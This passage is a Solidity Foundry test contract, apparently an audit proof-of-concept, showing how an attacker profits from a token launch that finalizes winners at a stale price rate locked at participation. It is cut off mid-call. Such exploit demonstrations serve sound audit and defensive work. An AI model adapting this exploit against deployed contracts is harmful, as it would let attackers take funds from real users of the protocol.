// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L11_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        _attacker(attacker);
        _victim(testWithdrawalAddress);
        _protocol(address(launch));

        vm.prank(admin.addr);
        currency.transfer(attacker, 2000 * 10 ** 18);

        bytes32 partId = keccak256("attackerPart");
        bytes32 userId = keccak256("attackerUser");
        _participate(attacker, partId, userId, 1000 * 10 ** 18);

        // Simulate a market price move: manager updates tokenPriceBps to 2x.
        _updatePrice(2 * 10 ** 18);

        // Operator finalizes the winner at the stale rate locked at participation.
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = partId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroup